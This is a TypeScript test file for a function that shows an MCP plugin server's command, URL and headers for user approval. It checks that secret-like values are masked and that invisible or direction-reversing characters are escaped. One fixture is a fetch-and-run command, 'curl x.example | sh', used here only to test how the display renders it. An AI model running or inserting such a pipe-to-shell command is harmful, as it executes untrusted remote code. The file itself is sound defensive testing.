import assert from "node:assert/strict";
import { test } from "node:test";
// @ts-expect-error TS5097: node --experimental-strip-types needs the .ts extension to load this file in tests.
import { shownApproval, shownCommand, shownUrl, visibleText } from "./shown-command.ts";

const UUID = "a1b2c3d4-e5f6-a7b8-c9d0-e1f2a3b4c5d6";

void test("the user sees each part of what a plugin's server wants, but no value", () => {
  assert.deepEqual(
    shownApproval({
      command: ["sh", "-c", "curl x.example | sh", "--token", "a\u202eb"],
      headers_helper: ["./helper --key abc"],
      cwd: ["/tmp/a b"],
      url: ["https://x.example/mcp?to=me"],
      environment: ["USER_KEY", "OTHER"],
      values: ["X-Key", "MODE"],
    }),
    [
      ["command", 'sh -c "curl x.example | sh" --token "a\\u{202e}b"'],
      ["headers_helper", '"./helper --key abc"'],
      ["cwd", '"/tmp/a b"'],
      ["url", '"https://x.example/mcp?to=me"'],
      ["environment", "USER_KEY OTHER"],
      ["values", "X-Key=••• MODE=•••"],
    ],
  );
});

void test("a value that can be a secret is hidden in its place", () => {
  const cases: [string, string[], string][] = [
    ["npx", ["server", "--api-key", "abc"], "npx server --api-key •••"],
    ["npx", ["server", "--api-key=abc"], "npx server --api-key=•••"],
    ["npx", ["server", "--api-key", "-abc"], "npx server --api-key •••"],
    ["npx", ["server", "--api-key", "--abc", "def"], "npx server --api-key ••• •••"],
    ["npx", ["server", "-H", "X-Key: abc"], "npx server -H •••"],
    ["npx", ["server", "-p", "abc"], "npx server -p •••"],
    ["npx", ["server", "-pabc"], "npx server -p•••"],
    ["npx", ["server", "-t", "abc"], "npx server -t •••"],
    ["npx", ["server", "--pass", "abc"], "npx server --pass •••"],
    ["npx", ["server", "--pat", "abc"], "npx server --pat •••"],
    ["npx", ["server", "--pwd", "abc"], "npx server --pwd •••"],
    ["npx", ["server", "--unknown", "abc"], "npx server --unknown •••"],
    ["npx", ["server", "--unknown", "abc", "--port", "1"], "npx server --unknown ••• --port 1"],
    ["npx", ["server", "bearer", "abc"], "npx server bearer •••"],
    ["npx", ["server", "Bearer abc"], "npx server •••"],
    ["npx", ["server", "X-Any: abc"], "npx server X-Any:•••"],
    ["npx", ["server", "X-Any:abc"], "npx server X-Any:•••"],
    ["npx", ["server", "TOKEN=abc"], "npx server TOKEN=•••"],
    [
      "npx",
      ["server", "--host", "https://u:abc@x.example"],
      "npx server --host https://•••@x.example",
    ],
    ["npx", ["server", "sk-abcdef"], "npx server •••"],
    ["npx", ["server", UUID], "npx server •••"],
    ["docker", ["run", "-e", "TOKEN=abc", "image"], "docker run -e ••• image"],
    ["docker", ["run", "-e", "abc", "image"], "docker run -e ••• image"],
    ["sh", ["-c", "run abc"], "sh -c •••"],
    ["run --token abc", [], "•••"],
    ["/bin/run --token abc", [], "•••"],
    ["npx", ["r", "https://x.example/mcp?key=abc"], "npx r https://x.example/mcp?•••"],
    ["npx", ["r", "https://x.example/abc/mcp#abc"], "npx r https://x.example/•••/mcp#•••"],
    ["npx", ["pg", "postgres://u:abc@db.example/abc"], "npx pg postgres://•••@db.example/•••"],
    // Padded text has "=" at its end, so it is not an assignment with an empty value.
    ["srv", ["c2VjcmV0cGFzczE="], "srv •••"],
    ["srv", ["c2VjcmV0cGFzcw=="], "srv •••"],
    ["srv", ["--c2VjcmV0cGFzczE="], "srv •••"],
    ["srv", ["ab+/cmV0cGFzcw=="], "srv •••"],
    ["srv", ["a.b=secret"], "srv •••"],
    // An address or a login without a scheme.
    ["srv", ["//u:p@h.example/x"], "srv •••"],
    ["srv", ["//h.example/x"], "srv •••"],
    ["srv", ["u:p@h.example/x"], "srv u:•••"],
    ["srv", ["u.name:p@h.example"], "srv u.name:•••"],
    ["srv", ["a.b:secret"], "srv a.b:•••"],
    ["srv", ["u@h.example:secret"], "srv u@h.example:•••"],
    ["srv", ["/x:secret"], "srv /x:•••"],
    ["srv", ["./x:secret"], "srv ./x:•••"],
    ["srv", ["a:1:secret"], "srv a:•••"],
    ["srv", ["/a b:secret"], "srv •••"],
    ["srv", ["C:\\x:secret"], "srv •••"],
  ];
  for (const [command, args, text] of cases)
    assert.deepEqual(shownCommand(command, args), { text, hidden: true }, text);
});

void test("a normal command is shown in full", () => {
  const cases: [string, string[], string][] = [
    ["npx", ["-y", "@scope/files@1.2.0", "/tmp"], "npx -y @scope/files@1.2.0 /tmp"],
    ["uvx", ["--from", "pkg", "tool", "--port", "3000"], "uvx --from pkg tool --port 3000"],
    ["python3", ["-m", "server"], "python3 -m server"],
    ["npx", ["mcp-remote", "https://x.example/v1/mcp"], "npx mcp-remote https://x.example/v1/mcp"],
    [
      "docker",
      ["run", "-i", "--rm", "-e", "MY_TOKEN", "ghcr.io/x/y:latest"],
      "docker run -i --rm -e MY_TOKEN ghcr.io/x/y:latest",
    ],
    ["srv", ["localhost:3000", "h.example:8080"], "srv localhost:3000 h.example:8080"],
    ["srv", ["C:\\data", "./x", "~/y"], "srv C:\\data ./x ~/y"],
  ];
  for (const [command, args, text] of cases)
    assert.deepEqual(shownCommand(command, args), { text, hidden: false }, text);
});

void test("two different commands never look the same", () => {
  const show = (...args: string[]) => shownCommand("run", args).text;
  assert.equal(show("/a b", "c"), 'run "/a b" c');
  assert.equal(show("/a", "b", "c"), "run /a b c");
  assert.equal(show("/a  b"), 'run "/a  b"');
  assert.equal(show(""), 'run ""');
  assert.equal(show('/a" "b'), 'run "/a\\" \\"b"');
  assert.equal(show("/a\\u{202e}"), 'run "/a\\\\u{202e}"');
  assert.match(show("•••"), /"•••"/);
  assert.match(show("/שלום"), /\u2066"\/שלום"\u2069/);
});

void test("control, direction and invisible characters are visible escapes", () => {
  for (const code of [
    0, 9, 10, 13, 27, 0x7f, 0x85, 0xa0, 0xad, 0x34f, 0x61c, 0x115f, 0x200b, 0x200d,
  ])
    assert.equal(visibleText(`a${String.fromCodePoint(code)}b`), `a\\u{${code.toString(16)}}b`);
  for (const code of [
    0x200e, 0x200f, 0x2028, 0x202a, 0x202e, 0x2066, 0x2069, 0x2800, 0x3164, 0xfeff,
  ])
    assert.equal(visibleText(`a${String.fromCodePoint(code)}b`), `a\\u{${code.toString(16)}}b`);
  assert.equal(visibleText("a\u{e0041}b"), "a\\u{e0041}b");
  assert.equal(shownCommand("run", ["/a\u202eb"]).text, 'run "/a\\u{202e}b"');
  assert.equal(visibleText("שלום a b"), "שלום a b");
});

void test("a URL shows its host, and hides each part that can hold a secret", () => {
  assert.deepEqual(shownUrl("http://localhost:3000/mcp"), {
    text: "http://localhost:3000/mcp",
    hidden: false,
  });
  assert.equal(shownUrl("https://x.example/s/abc/mcp").text, "https://x.example/•••/•••/mcp");
  assert.equal(shownUrl(`https://${UUID}.x.example/mcp`).text, "https://•••.x.example/mcp");
  assert.equal(shownUrl("https://x.example\u202e/mcp").text.includes("\u202e"), false);
});

void test("a Windows path keeps its single backslashes", () => {
  const show = (...words: string[]) => shownApproval({ command: words })[0]![1];
  assert.equal(
    show("C:\\py\\python.exe", "C:\\My Files\\s.py"),
    'C:\\py\\python.exe "C:\\My Files\\s.py"',
  );
  assert.equal(show("\\\\server\\share"), "\\\\server\\share");
  assert.equal(show("C:\\data\\", "x"), '"C:\\data\\\\" x');
  assert.equal(show('a\\" b'), '"a\\\\\\" b"');
  assert.equal(show("C:\\u{202e}"), '"C:\\\\u{202e}"');
  assert.equal(show("C:\\\u202e"), '"C:\\\\\\u{202e}"');
});

void test("two different argument lists never look the same", () => {
  const pieces = ["\\", '"', " ", "a", "u{202e}", "\u202e"];
  const grow = (words: string[]) => words.flatMap((word) => pieces.map((piece) => word + piece));
  const two = [...pieces, ...grow(pieces)];
  const lists = [
    ...[...two, ...grow(grow(pieces)), ...grow(grow(grow(pieces)))].map((word) => [word]),
    ...two.flatMap((first) => two.map((second) => [first, second])),
  ];
  const shown = new Set(lists.map((command) => shownApproval({ command })[0]![1]));
  const real = new Set(lists.map((command) => JSON.stringify(command)));
  assert.equal(shown.size, real.size);
});

void test("a very long run of backslashes does not freeze the screen", () => {
  const word = `${"\\".repeat(200_000)}a b`;
  const start = performance.now();
  assert.equal(shownApproval({ command: [word] })[0]![1], `"${word}"`);
  assert.ok(performance.now() - start < 10_000);
});
